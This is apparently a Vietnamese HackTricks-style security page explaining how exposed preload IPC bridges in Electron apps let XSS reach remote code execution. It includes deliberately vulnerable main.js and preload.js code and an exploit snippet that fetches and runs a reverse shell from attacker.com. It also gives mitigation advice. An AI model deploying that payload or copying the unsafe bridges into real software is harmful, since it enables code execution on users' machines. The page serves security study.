# Electron contextIsolation RCE qua IPC

{{#include ../../banners/hacktricks-training.md}}

Context isolation không khiến một preload bridge không an toàn trở nên an toàn. Nếu preload expose IPC có đặc quyền cho nội dung renderer, XSS hoặc renderer bị xâm phạm có thể gọi bridge đó; RCE sau đó phụ thuộc vào việc xác thực và các capability của handler tương ứng trong main process. Electron khuyến nghị expose một method hẹp cho mỗi operation, xác thực IPC sender và không bao giờ expose các primitive IPC thô.<sup>[[3]](#references)[[4]](#references)</sup>

**Hầu hết các ví dụ này được lấy từ đây** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Hãy xem video để biết thêm thông tin.<sup>[[1]](#references)</sup>

## Ví dụ 0

Ví dụ từ [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (trong các slide đó có ví dụ đầy đủ về cách MS Teams bị khai thác từ XSS thành RCE; đây chỉ là ví dụ rất cơ bản):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## Ví dụ 1

Kiểm tra cách `main.js` lắng nghe `getUpdate` và sẽ **tải xuống rồi thực thi bất kỳ URL nào** được truyền vào.\
Đồng thời kiểm tra cách `preload.js` **expose mọi sự kiện IPC** từ main.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## Ví dụ 2

Nếu preload expose `shell.openExternal` mà không xác thực scheme và đích đến, input do renderer kiểm soát có thể khởi chạy các trình xử lý bên ngoài đã đăng ký. Việc này có dẫn đến thực thi mã hay không phụ thuộc vào nền tảng, các trình xử lý đã cài đặt, scheme và phiên bản Electron; hãy giới hạn tính năng này trong allowlist tường minh gồm các đích `https:` dự kiến.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## Ví dụ 3

Nếu preload cho phép giao tiếp không hạn chế với main process, XSS có thể gửi tên channel và dữ liệu tùy ý. Tác động phụ thuộc vào các IPC handler đã đăng ký và các bước kiểm tra quyền của chúng.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Hacking ứng dụng desktop hiện đại bằng XSS và RCE — Hội thảo](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Cách tôi hack Microsoft Teams và nhận $150,000 tại Pwn2Own](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — Checklist bảo mật](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Context isolation và cách cung cấp API an toàn](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
